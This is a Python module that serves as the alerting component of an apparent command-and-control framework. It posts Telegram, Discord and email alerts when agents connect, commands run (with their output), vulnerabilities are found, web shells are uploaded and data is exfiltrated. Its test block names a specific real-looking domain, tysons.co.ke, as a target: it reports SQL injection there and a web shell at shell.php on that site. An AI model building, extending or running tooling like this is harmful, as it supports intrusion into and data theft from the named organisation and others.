#!/usr/bin/env python3
"""
Tysons Limited - Telegram/Discord Notifications
"""

import requests
import json
import time
import threading
from datetime import datetime

class NotificationManager:
    """Send notifications to multiple platforms"""
    
    def __init__(self):
        self.services = {}
        self.notification_queue = []
        self.running = True
        
    def add_telegram(self, bot_token, chat_id):
        """Add Telegram notification service"""
        self.services['telegram'] = {
            'type': 'telegram',
            'bot_token': bot_token,
            'chat_id': chat_id
        }
        return True
    
    def add_discord(self, webhook_url):
        """Add Discord notification service"""
        self.services['discord'] = {
            'type': 'discord',
            'webhook_url': webhook_url
        }
        return True
    
    def add_email(self, smtp_server, smtp_port, username, password, to_email):
        """Add email notification service"""
        self.services['email'] = {
            'type': 'email',
            'smtp_server': smtp_server,
            'smtp_port': smtp_port,
            'username': username,
            'password': password,
            'to_email': to_email
        }
        return True
    
    def send_notification(self, title, message, priority='normal'):
        """Send notification through all configured services"""
        notification = {
            'title': title,
            'message': message,
            'priority': priority,
            'timestamp': datetime.now().isoformat()
        }
        
        self.notification_queue.append(notification)
        self.process_notification(notification)
    
    def process_notification(self, notification):
        """Process a single notification"""
        for service_name, service in self.services.items():
            try:
                if service['type'] == 'telegram':
                    self.send_telegram(service, notification)
                elif service['type'] == 'discord':
                    self.send_discord(service, notification)
                elif service['type'] == 'email':
                    self.send_email(service, notification)
            except Exception as e:
                print(f"[-] Failed to send notification via {service_name}: {e}")
    
    def send_telegram(self, service, notification):
        """Send Telegram notification"""
        url = f"https://api.telegram.org/bot{service['bot_token']}/sendMessage"
        
        # Format message
        message = f"*{notification['title']}*\n\n{notification['message']}"
        
        # Add priority emoji
        if notification['priority'] == 'critical':
            message = f"🚨 {message}"
        elif notification['priority'] == 'high':
            message = f"⚠️ {message}"
        
        data = {
            'chat_id': service['chat_id'],
            'text': message,
            'parse_mode': 'Markdown'
        }
        
        response = requests.post(url, json=data, timeout=5)
        return response.status_code == 200
    
    def send_discord(self, service, notification):
        """Send Discord notification"""
        # Format message
        embed = {
            'title': notification['title'],
            'description': notification['message'],
            'color': 0x00ff41 if notification['priority'] == 'normal' else 0xff0044,
            'timestamp': notification['timestamp'],
            'footer': {'text': 'Tysons C2 Notification'}
        }
        
        data = {
            'embeds': [embed],
            'content': '' if notification['priority'] == 'normal' else '@here'
        }
        
        response = requests.post(
            service['webhook_url'],
            json=data,
            timeout=5
        )
        return response.status_code == 204
    
    def send_email(self, service, notification):
        """Send email notification"""
        try:
            import smtplib
            from email.mime.text import MIMEText
            
            msg = MIMEText(notification['message'])
            msg['Subject'] = notification['title']
            msg['From'] = service['username']
            msg['To'] = service['to_email']
            
            server = smtplib.SMTP(service['smtp_server'], service['smtp_port'])
            server.starttls()
            server.login(service['username'], service['password'])
            server.send_message(msg)
            server.quit()
            return True
        except:
            return False

# ============================================================================
# C2 NOTIFICATION INTEGRATION
# ============================================================================

class C2Notifier:
    """Integrate notifications with C2"""
    
    def __init__(self, notification_manager):
        self.notification_manager = notification_manager
        self.critical_events = []
        
    def notify_agent_connected(self, agent_id, hostname, ip):
        """Notify when agent connects"""
        self.notification_manager.send_notification(
            f"Agent Connected: {agent_id}",
            f"Hostname: {hostname}\nIP: {ip}\nAgent ID: {agent_id}",
            'high'
        )
    
    def notify_agent_disconnected(self, agent_id):
        """Notify when agent disconnects"""
        self.notification_manager.send_notification(
            f"Agent Disconnected: {agent_id}",
            f"Agent {agent_id} has disconnected",
            'high'
        )
    
    def notify_command_executed(self, agent_id, command, output):
        """Notify when command is executed"""
        self.notification_manager.send_notification(
            f"Command Executed: {agent_id}",
            f"Command: {command}\nOutput: {output[:200]}{'...' if len(output) > 200 else ''}",
            'normal'
        )
    
    def notify_vulnerability_found(self, url, vulnerability):
        """Notify when vulnerability is found"""
        self.notification_manager.send_notification(
            f"Vulnerability Found: {url}",
            f"Type: {vulnerability}\nURL: {url}",
            'critical'
        )
    
    def notify_shell_uploaded(self, url, shell_type):
        """Notify when shell is uploaded"""
        self.notification_manager.send_notification(
            f"Shell Uploaded: {shell_type}",
            f"URL: {url}\nType: {shell_type}",
            'critical'
        )
    
    def notify_data_exfiltrated(self, data_type, count):
        """Notify when data is exfiltrated"""
        self.notification_manager.send_notification(
            f"Data Exfiltrated: {data_type}",
            f"Type: {data_type}\nRecords: {count}",
            'high'
        )

# ============================================================================
# MAIN
# ============================================================================

if __name__ == "__main__":
    # Initialize notification manager
    nm = NotificationManager()
    
    # Add services
    nm.add_telegram(
        bot_token='YOUR_BOT_TOKEN',
        chat_id='YOUR_CHAT_ID'
    )
    nm.add_discord(
        webhook_url='YOUR_WEBHOOK_URL'
    )
    
    # Create notifier
    notifier = C2Notifier(nm)
    
    # Test notification
    notifier.notify_agent_connected('test123', 'test-host', '192.168.1.100')
    notifier.notify_vulnerability_found('https://tysons.co.ke', 'SQL Injection')
    notifier.notify_shell_uploaded('https://tysons.co.ke/shell.php', 'Web Shell')
